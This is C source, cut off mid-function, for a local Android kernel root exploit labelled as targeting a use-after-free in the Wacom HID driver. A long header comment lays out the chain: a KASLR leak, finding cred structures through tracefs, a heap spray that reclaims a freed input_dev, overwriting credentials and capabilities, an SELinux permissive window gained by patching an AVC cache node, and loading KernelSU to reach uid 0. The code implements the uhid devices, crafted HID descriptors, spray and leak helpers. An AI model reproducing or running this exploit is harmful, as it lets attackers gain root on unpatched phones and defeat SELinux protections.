/*
 * CVE-2026-99491 - HID wacom: dangling sibling touch_input UAF -> controlled call
 * Target : aarch64 Android, kernel 5.15 (uhid write ABI, shell domain)
 * Kernel : drivers/hid/wacom_sys.c as of 5.15.178 (pre-6.12.117 fix
 *          ef32877368a7 / 1178927ffa54)
 * SELinux: Enforcing (uhid write + evdev read + tracefs allowed for shell)
 * Patches: absent (shared->touch_input never cleared on sibling removal)
 * Mitig. : CFI_CLANG=y (classic CFI), KASLR on (slide leaked here), SMEP/SMAP on
 * Status : EXP - temporary KernelSU root (su -c id -> uid 0, u:r:ksu:s0)
 *
 * Chain
 * -----
 * 1. KASLR: a uhid device's descriptor carries a forged ToolSerial usage
 *    array (wacom_wac_pen_serial_enforce OOB read, CVE-2026-98499), so an
 *    INPUT2 report reads 32 bits at uhid + 88 + 4*index and delivers them
 *    as EV_MSC/MSC_SERIAL on the evdev node.  Index 2288/2289 give
 *    worker.func (uhid_device_add_worker.cfi_jt) -> slide.
 * 2. Cred discovery: the shell is in readtracefs and may write the
 *    kmem/rss_stat trigger, which enables kmem_cache_alloc/kmalloc.  A
 *    child is forked with an exec handshake; its post-exec committed cred
 *    (bytes_req 0xa8, prepare_creds call-site low21 0x18585c) and the
 *    lsm_cred_alloc blob appear as pairs in the per-CPU raw ring.
 * 3. Write primitive: the 99491 UAF frees the sibling touch input_dev
 *    (kmalloc-2k); the pad's MUTE_DEVICE report still calls input_event()
 *    on it.  Reclaiming the slot with an skb payload yields a fake
 *    input_dev whose vals pointer is arbitrary; input_handle_event()
 *    stores a fixed 8-byte input_value there with no indirect call (so
 *    classic CFI never runs):
 *      - switch word 05 00 0e 00 00 00 00 00  {EV_SW, SW_MUTE_DEVICE, 0}
 *      - SYN word: leave sw[] clear so the switch event is dropped and
 *        input_sync's EV_SYN/SYN_REPORT appends input_value(0,0,0) --
 *        eight clean zero bytes.
 * 4. Credential patch: the euid oracle writes cred+0x10 (euid=0,
 *    sgid=0x000e0005) and the child reports geteuid() through the status
 *    pipe; the live cred is the first hit.  Three overlapping stores at
 *    R+0x36/+0x3a/+0x3e pin CapEff/CapBnd = 0x0005000e0005000e
 *    (DAC_OVERRIDE, DAC_READ_SEARCH, FOWNER, SYS_MODULE, SYS_CHROOT,
 *    MAC_ADMIN, SYSLOG, WAKE_ALARM, bits 48/50) and are verified from
 *    the child's /proc/self/status.
 * 5. Permissive window without touching selinux_state: the SYN zero
 *    word sets fsuid=fsgid=0, so the child opens the root-owned 0644
 *    selinuxfs enforce file through the owner DAC bits (no
 *    CAP_DAC_OVERRIDE, whose capability-class check denies shell).  Its
 *    denied write allocates a 96-byte struct avc_node; kprobes verify
 *    the tclass=1/requested=128 decision and correlate the node returned
 *    by avc_alloc_node inside avc_insert, while kmem_cache_alloc low21
 *    0xc44e0 identifies that raw allocation.  The switch word at
 *    node+0x1c sets AVD_FLAGS_PERMISSIVE (ae.avd.flags bit 0),
 *    so avc_denied() returns 0 for the cached decision and the child's
 *    own setenforce write is allowed.  selinux_state and the adjacent
 *    sel_netport_hash are never written (the old selinux_state-6 store
 *    corrupted that list and could panic a later port-255 bind).
 * 6. KernelSU bootstrap: the parent patches android13-5.15_kernelsu.ko
 *    for this boot's slide into the run directory ksu-patched.ko (the
 *    child's fsuid 0 cannot create files there); the child loads it in
 *    the permissive window with finit_module, restores Enforcing
 *    immediately, runs ksud install and GRANT_ROOT.  su -c id then
 *    returns uid 0 in u:r:ksu:s0.
 *
 * Every target is reached through the direct vals pointer, so the old
 * anchor search and the 24-byte evdev record chain are not needed.
 *
 * Offsets are for the Diting 5.10.246 device build (vmlinux .symtab +
 * disassembly):
 * uhid_device: input_buf@80 (size@84, data@86), waitq@4464,
 *   qlock@4488, head@4492, tail@4493, outq@4496, worker@9216.
 * input_dev: evbit@40, swbit@200, sw@464, num_vals@1520, max_vals@1524,
 *   vals@1528.
 * cred: usage@0, uid@4, gid@8, suid@0xc, sgid@0x10, euid@0x14, egid@0x18,
 *   fsuid@0x1c, fsgid@0x20, securebits@0x24, cap_inheritable@0x28,
 *   cap_permitted@0x30, cap_effective@0x38, cap_bset@0x40,
 *   cap_ambient@0x48, security@0x78.
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/input.h>
#include <linux/uhid.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "ksu_boot.h"

/* --- app-owned runtime directory ---------------------------------------
 * Every mutable path lives inside the private shell-created directory named
 * by CVE99491_RUN_DIR.  The shared /data/local/tmp directory is never used.
 */
#define CVE99491_RUN_PREFIX "/data/local/tmp/ghostlock-cve99491-"
static char g_cve99491_dir[192];
static char g_cve99491_ksu_cfg[512];
static char g_cve99491_go_flag[512];
static char g_cve99491_child_out[512];
static char g_cve99491_exec_out[512];
static char g_cve99491_sh_out[512];
static char g_cve99491_ksu_out[512];
static char g_cve99491_rs_cmd[512];
static char g_cve99491_rs_out[512];
static char g_cve99491_rs_status[512];
static char g_cve99491_rs_log[512];

static int cve99491_make_path(char *out, size_t cap, const char *name)
{
    int n = snprintf(out, cap, "%s/%s", g_cve99491_dir, name);

    return (n < 0 || (size_t)n >= cap) ? -1 : 0;
}

static int cve99491_init_paths(void)
{
    const char *dir = getenv("CVE99491_RUN_DIR");
    const char *prefix = CVE99491_RUN_PREFIX;
    size_t pre = strlen(prefix);
    size_t len;
    struct stat st;

    if (!dir || strncmp(dir, prefix, pre) != 0)
        return -1;
    len = strlen(dir);
    if (len <= pre || len >= sizeof(g_cve99491_dir) - 64)
        return -1;
    for (const char *p = dir + pre; *p; p++) {
        unsigned char c = (unsigned char)*p;

        if (!((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
              (c >= '0' && c <= '9') || c == '-' || c == '_'))
            return -1;
    }
    if (lstat(dir, &st) != 0 || !S_ISDIR(st.st_mode) ||
        st.st_uid != getuid() || (st.st_mode & 0777) != 0711)
        return -1;
    memcpy(g_cve99491_dir, dir, len + 1);
    if (cve99491_make_path(g_cve99491_ksu_cfg, sizeof(g_cve99491_ksu_cfg),
                         "ksu.cfg") != 0 ||
        cve99491_make_path(g_cve99491_go_flag, sizeof(g_cve99491_go_flag),
                         "go.flag") != 0 ||
        cve99491_make_path(g_cve99491_child_out, sizeof(g_cve99491_child_out),
                         "child.out") != 0 ||
        cve99491_make_path(g_cve99491_exec_out, sizeof(g_cve99491_exec_out),
                         "exec.out") != 0 ||
        cve99491_make_path(g_cve99491_sh_out, sizeof(g_cve99491_sh_out),
                         "sh.out") != 0 ||
        cve99491_make_path(g_cve99491_ksu_out, sizeof(g_cve99491_ksu_out),
                         "ksu.out") != 0 ||
        cve99491_make_path(g_cve99491_rs_cmd, sizeof(g_cve99491_rs_cmd),
                         "cmd") != 0 ||
        cve99491_make_path(g_cve99491_rs_out, sizeof(g_cve99491_rs_out),
                         "cmd.out") != 0 ||
        cve99491_make_path(g_cve99491_rs_status, sizeof(g_cve99491_rs_status),
                         "cmd.status") != 0 ||
        cve99491_make_path(g_cve99491_rs_log, sizeof(g_cve99491_rs_log),
                         "srv.log") != 0)
        return -1;
    return 0;
}

#define WACOM_VID 0x056a
#define PHYS_COMMON "uhidpair/99"
#define NAME_TOUCH "wacom-pair-touch"
#define NAME_PAD   "wacom-pair-pad"
#define NAME_ANCHOR "wacom-anchor"

/* Device build symbols (link-time VAs, vmlinux.elf .symtab).  INIT_WORK()
 * stores the CFI jump-table thunk, so the leaked worker.func is the
 * uhid_device_add_worker.cfi_jt address, not the function itself. */
#define SYM_UHID_WORKER     0xffffffc00983eaf8ULL /* add_worker.cfi_jt */
#define SYM_EVDEV_EVENTS    0xffffffc008f69b2cULL /* evdev_events */
#define SYM_EVDEV_EVENTS_JT 0xffffffc009816178ULL /* evdev_events.cfi_jt */
#define SYM_SELINUX_BLOB_SIZES 0xffffffc00a2fac40ULL /* selinux_blob_sizes */
#define SYM_SELINUX_STATE   0xffffffc00aa53b90ULL /* enforcing@0, checkreqprot@1,
                                                   * initialized@2, policycap@3 */
#define UHID_WAITQ_SELF     0x1178ULL             /* &waitq.head (offsetof+8) */

/* input core / evdev field offsets (5.15 build). */
#define DEV_EVBIT        40
#define DEV_SWBIT        200
#define DEV_SW           464
#define DEV_ABSBIT       152
#define DEV_ABSINFO      344
#define DEV_EVENT        496
#define DEV_GRAB         504
#define DEV_EVENT_LOCK   512
#define DEV_H_LIST       1472
#define DEV_NUM_VALS     1504
#define DEV_MAX_VALS     1508
#define DEV_VALS         1512
#define DEV_TIMESTAMP0   1544  /* timestamp[INPUT_CLK_REAL] */
#define DEV_TIMESTAMP    1552  /* timestamp[INPUT_CLK_MONO] */
#define DEV_INHIBITED    1568
#define HD_PRIVATE       0
#define HD_DEV           24
#define HD_HANDLER       32
#define HR_EVENT         8
#define HR_EVENTS        16
#define HR_FILTER        24
#define EVD_GRAB         0x58
#define CLI_HEAD         0
#define CLI_TAIL         4
#define CLI_PACKET_HEAD  8
#define CLI_BUFFER_LOCK  12
#define CLI_CLK_TYPE     72
#define CLI_REVOKED      76
#define CLI_BUFSIZE      336
#define CLI_BUFFER       344

/* stage 2: fake objects inside the anchor input_buf (A + 86 + off).
 * C_OFF_EVD must be 2 mod 8: evdev + 0x58 is loaded with ldar and has to
 * be naturally aligned. */
#define C_OFF_EVD 130   /* struct evdev (only .grab is read) */
#define C_OFF_H   512   /* struct input_handle */
#define C_OFF_P   584   /* struct input_handler */
#define C_OFF_CLI 800   /* struct evdev_client (residue-adjusted) */
#define C_OFF_E   2100  /* pre-filled input_value entry */
#define C_OFF_TS  2400  /* fake input_dev for input_get_timestamp */

/* stage 2: cred leak through the kmem tracepoint. */
#define TR_PATH "/sys/kernel/tracing"
#define TR_PAGE 4096UL
/* diting 5.10.246 release (5.10.246-android12-9-00021-gc9ff65e4f0d7-
 * ab15866348): sizeof(struct cred) = 168 (0xa8), cred->security at +120
 * (0x78).  The profile's trace.gfp (offset 20, size 4) is for page-alloc
 * tracing; this cred/blob trace path does not use it. */
#define CRED_REQ 0xa8ULL        /* sizeof(struct cred) = 168 */
#define CRED_SITE_LOW21 0x18585cUL /* prepare_creds -> cred_jar alloc */
#define BLOB_SITE_LOW21 0xbc868UL  /* security_prepare_creds -> __kmalloc(blob) */
#define BLOB_REQ_MIN 24ULL
#define BLOB_REQ_MAX 32ULL
/* Per-policy/profile constants, measured once during research:
 * u:r:init:s0 = 72 and selinux_blob_sizes.lbs_cred = 0 on this build. */
#define SID_INIT_PROFILE 72u
#define LBS_CRED_PROFILE 0u
#define TRACE_BUF_BYTES (16UL << 20)

/* Fake-structure offsets inside input_buf data (uhid + 86).  OFF_EVDEV
 * must be 2 mod 8 so that evdev + 0x58 is naturally aligned (ldar). */
#define OFF_HANDLE 512
#define OFF_AHANDLER 592   /* input_handler for the evdev chain */
#define OFF_EVDEV  642
#define OFF_CLIENT 762
#define OFF_VALS   1200
#define OFF_FDEV   2048
/* The record that lands on A->waitq.head.next is the EV_SW event written
 * by the kernel: struct input_event { sec, usec, type=EV_SW, code=SW_MUTE_DEVICE,
 * value }.  Its low 32 bits are (code << 16) | type = 0x000e0005. */
#define EXPECT_VALUE ((14u << 16) | 5u)

/* 1664-byte AF_UNIX SOCK_STREAM messages are the upstream kmalloc-2k
 * reclaim layout for the freed input_dev. */
#define SPRAY_LEN 1664UL
#define SPRAY_PAIRS 24
#define UAF_TRIGGER_GUARD_MS 1L

static long now_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000LL + ts.tv_nsec / 1000000;
}

static long long now_us_mono(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long long)ts.tv_sec * 1000000LL + ts.tv_nsec / 1000;
}

static void sleep_us_exact(long long us) {
    struct timespec ts;

    if (us <= 0)
        return;
    ts.tv_sec = (time_t)(us / 1000000LL);
    ts.tv_nsec = (long)((us % 1000000LL) * 1000LL);
    while (nanosleep(&ts, &ts) != 0) {
        if (errno != EINTR) {
            perror("nanosleep");
            return;
        }
    }
}

static void sleep_until_us(long long deadline_us) {
    long long now = now_us_mono();

    if (deadline_us > now)
        sleep_us_exact(deadline_us - now);
}

/* Exact pin with a read-back: sesame's lesson is that a successful
 * sched_setaffinity alone can still be overridden by vendor/cpuset masks. */
static int cpu_mask_is_exact(const cpu_set_t *mask, int cpu) {
    int n = 0;

    if (cpu < 0 || cpu >= CPU_SETSIZE)
        return 0;
    for (int c = 0; c < CPU_SETSIZE; c++)
        if (CPU_ISSET(c, mask))
            n++;
    return n == 1 && CPU_ISSET(cpu, mask);
}

static int pin_cpu_exact(int cpu, const char *who) {
    cpu_set_t one, rb;

    if (cpu < 0 || cpu >= CPU_SETSIZE)
        return -1;
    CPU_ZERO(&one);
    CPU_SET(cpu, &one);
    if (sched_setaffinity(0, sizeof(one), &one) != 0) {
        fprintf(stderr, "[!] pin %s: set cpu%d errno=%d\n", who, cpu, errno);
        return -1;
    }
    CPU_ZERO(&rb);
    if (sched_getaffinity(0, sizeof(rb), &rb) != 0) {
        fprintf(stderr, "[!] pin %s: read-back cpu%d errno=%d\n",
                who, cpu, errno);
        return -1;
    }
    if (!cpu_mask_is_exact(&rb, cpu)) {
        int n = 0;

        for (int c = 0; c < CPU_SETSIZE; c++)
            if (CPU_ISSET(c, &rb))
                n++;
        fprintf(stderr, "[!] pin %s: read-back for cpu%d not exact (%d cpu%s)\n",
                who, cpu, n, n == 1 ? "" : "s");
        return -1;
    }
    return 0;
}

/* Prefer `pref`, then try the other CPUs in `allowed`; every accepted pin is
 * read-back verified. */
static int pin_cpu_preferred(int pref, const cpu_set_t *allowed,
                             const char *who) {
    if (pref >= 0 && pref < CPU_SETSIZE && CPU_ISSET(pref, allowed) &&
        pin_cpu_exact(pref, who) == 0)
        return pref;
    for (int c = 0; c < CPU_SETSIZE; c++) {
        if (!CPU_ISSET(c, allowed) || c == pref)
            continue;
        if (pin_cpu_exact(c, who) == 0) {
            fprintf(stderr, "[*] pin %s: cpu%d refused; moved to cpu%d\n",
                    who, pref, c);
            return c;
        }
    }
    fprintf(stderr, "[-] pin %s: no allowed CPU accepted an exact pin\n", who);
    return -1;
}

static int uhid_open(void) {
    int fd = open("/dev/uhid", O_RDWR | O_CLOEXEC | O_NONBLOCK);
    if (fd < 0) perror("open /dev/uhid");
    return fd;
}

static int uhid_create(int fd, const char *name, const char *phys,
                       unsigned pid, const unsigned char *rdesc, size_t rlen) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_CREATE2;
    strncpy((char *)ev.u.create2.name, name, sizeof(ev.u.create2.name) - 1);
    if (phys)
        strncpy((char *)ev.u.create2.phys, phys, sizeof(ev.u.create2.phys) - 1);
    strncpy((char *)ev.u.create2.uniq, name, sizeof(ev.u.create2.uniq) - 1);
    memcpy(ev.u.create2.rd_data, rdesc, rlen);
    ev.u.create2.rd_size = rlen;
    ev.u.create2.bus = BUS_USB;
    ev.u.create2.vendor = WACOM_VID;
    ev.u.create2.product = pid;
    if (write(fd, &ev, sizeof(ev)) < 0) {
        perror("UHID_CREATE2");
        return -1;
    }
    return 0;
}

static int uhid_destroy(int fd) {
    struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_DESTROY;
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

/* Full-event INPUT2 write for the anchor: report id 1, InRange at data[1],
 * and the 4096-byte payload (fake structures live at fixed data offsets). */
static int uhid_input2(int fd, const unsigned char *payload, int inrange) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = 6;
    if (payload)
        memcpy(ev.u.input2.data, payload, sizeof(ev.u.input2.data));
    ev.u.input2.data[0] = 0x01;           /* report id 1 */
    ev.u.input2.data[1] = inrange ? 1 : 0;/* InRange */
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

/* Raw INPUT2 write with an explicit report payload (pad trigger). */
static int uhid_input_raw(int fd, const unsigned char *data, size_t n) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = n;
    memcpy(ev.u.input2.data, data, n);
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

static int pump_until_start(int fd, long deadline_ms) {
    struct uhid_event ev, rep;
    while (now_ms() < deadline_ms) {
        ssize_t n = read(fd, &ev, sizeof(ev));
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            sleep_us_exact(1000);
            continue;
        }
        if (n <= 0)
            continue;
        if (ev.type == UHID_START)
            return 1;
        if (ev.type == UHID_GET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_GET_REPORT_REPLY;
            rep.u.get_report_reply.id = ev.u.get_report.id;
            write(fd, &rep, sizeof(rep));
        } else if (ev.type == UHID_SET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_SET_REPORT_REPLY;
            rep.u.set_report_reply.id = ev.u.set_report.id;
            write(fd, &rep, sizeof(rep));
        }
    }
    return 0;
}

/* Wait until the uhid queue drains (two consecutive EAGAIN reads). */
static int pump_drain(int fd, long deadline_ms) {
    struct uhid_event ev, rep;
    int idle = 0;
    while (now_ms() < deadline_ms) {
        ssize_t n = read(fd, &ev, sizeof(ev));
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            if (++idle >= 2)
                return 0;
            usleep(10000);
            continue;
        }
        idle = 0;
        if (n <= 0)
            continue;
        if (ev.type == UHID_GET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_GET_REPORT_REPLY;
            rep.u.get_report_reply.id = ev.u.get_report.id;
            write(fd, &rep, sizeof(rep));
        } else if (ev.type == UHID_SET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_SET_REPORT_REPLY;
            rep.u.set_report_reply.id = ev.u.set_report.id;
            write(fd, &rep, sizeof(rep));
        }
    }
    return -1;
}

/* Descriptor: Digitizer/Pen with ToolSerial usage at array index `index`.
 * The 32-bit field reads uhid_device + 88 + 4*index in
 * wacom_wac_pen_serial_enforce(). */
static size_t gen_rdesc(unsigned index, unsigned char *out) {
    static const unsigned char tpl[] = {
        0x05, 0x0d, 0x09, 0x02, 0xa1, 0x01,
        0x05, 0x0d, 0x09, 0x20, 0xa1, 0x00,
        0x85, 0x01,
        0x05, 0x0d, 0x09, 0x32, 0x15, 0x00, 0x25, 0x01,
        0x75, 0x08, 0x95, 0x01, 0x81, 0x02,
        0x05, 0x0d, 0x1a, 0x00, 0x01,
        0x2a, 0x00, 0x00,           /* Usage Maximum (patched) */
        0x09, 0x5b,
        0x15, 0x00, 0x27, 0xff, 0xff, 0xff, 0x7f,
        0x75, 0x20, 0x95, 0x01, 0x81, 0x02,
        0xc0, 0xc0
    };
    unsigned usage_max = 0x0100 + index - 1;
    memcpy(out, tpl, sizeof(tpl));
    for (size_t i = 0; i + 2 < sizeof(tpl); i++) {
        if (out[i] == 0x2a && out[i + 3] == 0x09 && out[i + 4] == 0x5b) {
            out[i + 1] = usage_max & 0xff;
            out[i + 2] = usage_max >> 8;
            break;
        }
    }
    return sizeof(tpl);
}

/* --- evdev node discovery ------------------------------------------- */

/* Dynamic uhid devices can push the evdev minor high (event256+ was seen)
 * and a run may leave nodes behind, so keep room for the whole set. */
#define MAXEV 256
static int list_events(char names[MAXEV][16]) {
    DIR *d = opendir("/dev/input");
    int n = 0;
    struct dirent *e;
    if (!d)
        return 0;
    while ((e = readdir(d)) && n < MAXEV) {
        if (strncmp(e->d_name, "event", 5) == 0)
            snprintf(names[n++], 16, "%s", e->d_name);
    }
    closedir(d);
    return n;
}

static int find_new_event(char old[MAXEV][16], int nold, char *out, size_t outsz,
                          long timeout_ms) {
    long dl = now_ms() + timeout_ms;
    while (now_ms() < dl) {
        char cur[MAXEV][16];
        int n = list_events(cur);
        for (int i = 0; i < n; i++) {
            int seen = 0;
            for (int j = 0; j < nold; j++)
                if (!strcmp(cur[i], old[j])) { seen = 1; break; }
            if (!seen) {
                snprintf(out, outsz, "/dev/input/%s", cur[i]);
                return 0;
            }
        }
        usleep(10000);
    }
    return -1;
}

/* Read one MSC_SERIAL value from an open evdev fd (non-blocking). */
static int read_msc_serial(int evfd, unsigned *val, long timeout_ms) {
    long dl = now_ms() + timeout_ms;
    struct input_event ev;
    while (now_ms() < dl) {
        ssize_t n = read(evfd, &ev, sizeof(ev));
        if (n == (ssize_t)sizeof(ev)) {
            if (ev.type == EV_MSC && ev.code == MSC_SERIAL) {
                *val = (unsigned)ev.value;
                return 0;
            }
            continue;
        }
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK))
            usleep(5000);
        else
            usleep(5000);
    }
    return -1;
}

/* Drop queued evdev events, then send a report and read the leaked word. */
static int leak_read(int uhidfd, int evfd, const unsigned char *payload,
                     int inrange, unsigned *val) {
    struct input_event ev;
    while (read(evfd, &ev, sizeof(ev)) == (ssize_t)sizeof(ev))
        ;
    if (uhid_input2(uhidfd, payload, inrange) < 0)
        return -1;
    return read_msc_serial(evfd, val, 500);
}

/* --- UAF trigger devices (T/P pair, same as the PoC) ----------------- */

static const unsigned char rdesc_touch[] = {
    0x05, 0x0d, 0x09, 0x04, 0xa1, 0x01, 0x85, 0x01,
    0x05, 0x0d, 0x09, 0x22, 0xa1, 0x00,
    0x09, 0x42, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x09, 0x32, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x05, 0x01, 0x09, 0x30,
    0x16, 0x01, 0x00, 0x26, 0xff, 0x7f,
    0x75, 0x10, 0x95, 0x01, 0x81, 0x02,
    0x09, 0x31, 0x26, 0xff, 0x7f, 0x75, 0x10, 0x95, 0x01, 0x81, 0x02,
    0xc0,
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x81, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0
};

static const unsigned char rdesc_pad[] = {
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x01, 0x85, 0x02,
    0x05, 0x0d, 0x09, 0x20, 0xa1, 0x02,
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x86, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x06, 0x0d, 0xff, 0x0a, 0x54, 0x04,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0, 0xc0
};

static int spray_fd[SPRAY_PAIRS][2];

static int spray_setup(void) {
    int rcv = 1048576;
    for (int p = 0; p < SPRAY_PAIRS; p++) {
        spray_fd[p][0] = spray_fd[p][1] = -1;
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, spray_fd[p]) < 0) {
            perror("socketpair");
            return -1;
        }
        for (int e = 0; e < 2; e++) {
            setsockopt(spray_fd[p][e], SOL_SOCKET, SO_RCVBUF, &rcv, sizeof(rcv));
            setsockopt(spray_fd[p][e], SOL_SOCKET, SO_SNDBUF, &rcv, sizeof(rcv));
        }
    }
    return 0;
}

static int spray_fire(long n, const unsigned char *buf) {
    cpu_set_t saved, one;
    int avail = 0;
    long per_cpu, extra;

    if (n <= 0)
        return 0;
    if (sched_getaffinity(0, sizeof(saved), &saved) < 0)
        return -1;
    for (int c = 0; c < CPU_SETSIZE; c++)
        if (CPU_ISSET(c, &saved))
            avail++;
    if (avail <= 0)
        return -1;
    if (avail == 1) {
        /* direct_uaf_write_ex pinned and read-back verified this exact CPU
         * before freeing the target.  Keep every spray write on it and do
         * not round-trip sched_setaffinity per chunk. */
        for (long i = 0; i < n; i++) {
            int p = (int)(i % SPRAY_PAIRS);
            if (write(spray_fd[p][0], buf, SPRAY_LEN) != (ssize_t)SPRAY_LEN) {
                perror("spray write");
                return -1;
            }
        }
        return 0;
    }
    {
        int verified[CPU_SETSIZE];
        int nv = 0;

        for (int c = 0; c < CPU_SETSIZE; c++) {
            if (!CPU_ISSET(c, &saved))
                continue;
            if (pin_cpu_exact(c, "spray") == 0)
                verified[nv++] = c;
        }
        if (nv == 0) {
            (void)sched_setaffinity(0, sizeof(saved), &saved);
            return -1;
        }
        per_cpu = n / nv;
        extra = n % nv;
        for (int j = 0; j < nv; j++) {
            int c = verified[j];
            long count = per_cpu + (j < extra ? 1 : 0);

            CPU_ZERO(&one);
            CPU_SET(c, &one);
            if (sched_setaffinity(0, sizeof(one), &one) != 0 ||
                sched_getaffinity(0, sizeof(one), &one) != 0 ||
                !cpu_mask_is_exact(&one, c)) {
                fprintf(stderr, "[-] spray: lost cpu%d after read-back\n", c);
                (void)sched_setaffinity(0, sizeof(saved), &saved);
                return -1;
            }
            for (long i = 0; i < count; i++) {
                int p = (int)(i % SPRAY_PAIRS);
                if (write(spray_fd[p][0], buf, SPRAY_LEN) !=
                    (ssize_t)SPRAY_LEN) {
                    perror("spray write");
                    (void)sched_setaffinity(0, sizeof(saved), &saved);
                    return -1;
                }
            }
        }
        (void)sched_setaffinity(0, sizeof(saved), &saved);
    }
    return 0;
}

static int spray_spread(long n, long ms, const unsigned char *buf) {
    const long chunk = 384;
    long chunks = (n + chunk - 1) / chunk;
    long long start_us, total_us;

    if (n <= 0)
        return 0;
    if (ms < 1)
        ms = 1;
    start_us = now_us_mono();
    total_us = (long long)ms * 1000LL;
    for (long c = 0; c < chunks; c++) {
        long k = (c == chunks - 1) ? n - chunk * (chunks - 1) : chunk;

        if (c > 0) {
            /* Absolute schedule: syscall/sleep latency of earlier chunks
             * does not accumulate, so the total spread stays near `ms`. */
            long long due = start_us + total_us * c / (chunks - 1);

            sleep_until_us(due);
        }
        if (k > 0 && spray_fire(k, buf) < 0)
            return -1;
    }
    return 0;
}

static void spray_release(void) {
    for (int p = 0; p < SPRAY_PAIRS; p++) {
        if (spray_fd[p][0] >= 0) {
            close(spray_fd[p][0]);
            close(spray_fd[p][1]);
            spray_fd[p][0] = spray_fd[p][1] = -1;
        }
    }
}

/* Free every sprayed skb so the next attempt can reclaim the same slot. */
static void spray_drain(void) {
    static unsigned char tmp[65536];
    for (int p = 0; p < SPRAY_PAIRS; p++) {
        if (spray_fd[p][1] < 0)
            continue;
        for (;;) {
            ssize_t n = recv(spray_fd[p][1], tmp, sizeof(tmp), MSG_DONTWAIT);
            if (n < 0 && errno == EINTR)
                continue;
            if (n <= 0)
                break;
        }
    }
}

/* --- anchor setup/leak helpers --------------------------------------- */

struct anchor {
    int fd;
    int evfd;
    unsigned char rdesc[64];
    size_t rlen;
    char node[32];
};

/* Create an anchor device, wait for its evdev node, probe and drain. */
static int anchor_create(struct anchor *a, unsigned index) {
    char old[MAXEV][16];
    int nold = list_events(old);
    a->rlen = gen_rdesc(index, a->rdesc);
    a->fd = uhid_open();
    if (a->fd < 0)
        return -1;
    if (uhid_create(a->fd, NAME_ANCHOR, NULL, 0x2200 + index, a->rdesc,
                    a->rlen) < 0)
        return -1;
    /* hid-wacom probe + input registration runs asynchronously and can
     * take longer than a second under load. */
    if (find_new_event(old, nold, a->node, sizeof(a->node), 3000) < 0) {
        fprintf(stderr, "[-] no evdev node for anchor index %u\n", index);
        return -1;
    }
    a->evfd = open(a->node, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (a->evfd < 0) {
        perror("open evdev");
        return -1;
    }
    if (!pump_until_start(a->fd, now_ms() + 3000)) {
        fprintf(stderr, "[-] probe did not start (index %u)\n", index);
        return -1;
    }
    pump_drain(a->fd, now_ms() + 500);
    return 0;
}

static void anchor_close(struct anchor *a) {
    if (a->evfd >= 0)
        close(a->evfd);
    if (a->fd >= 0) {
        uhid_destroy(a->fd);
        close(a->fd);
    }
    a->fd = a->evfd = -1;
}

/* Leak one 32-bit word at index `index` from a fresh anchor. */
static int leak_word(unsigned index, unsigned *val) {
    struct anchor a = { .fd = -1, .evfd = -1 };
    if (anchor_create(&a, index) < 0) {
        anchor_close(&a);
        return -1;
    }
    int rc = leak_read(a.fd, a.evfd, NULL, 1, val);
    anchor_close(&a);
    return rc;
}

/* --- stage 2: cred leak through the kmem tracepoint ------------------ */

static int trace_wr(const char *path, const char *s) {
    int fd = open(path, O_WRONLY);
    if (fd < 0)
        return -1;
    ssize_t n = write(fd, s, strlen(s));
    close(fd);
    return n < 0 ? -1 : 0;
}

static void trace_drain_cpu(int cpu) {
    static unsigned char tmp[65536];
    char path[128];
    snprintf(path, sizeof(path), TR_PATH "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return;
    /* Bounded: a live ring can otherwise be drained forever. */
    size_t total = 0;
    while (total < (16UL << 20)) {
        ssize_t n = read(fd, tmp, sizeof(tmp));
        if (n <= 0)
            break;
        total += (size_t)n;
    }
    close(fd);
}

static void trace_reset(void) {
    int fd = open(TR_PATH "/trace", O_WRONLY | O_TRUNC);
    if (fd >= 0)
        close(fd);
    for (int c = 0; c < 8; c++)
        trace_drain_cpu(c);
}

/* Fire rss_stat so the world-writable trigger enables kmem_cache_alloc. */
static void trace_kick(void) {
    size_t n = 4UL << 20;
    unsigned char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
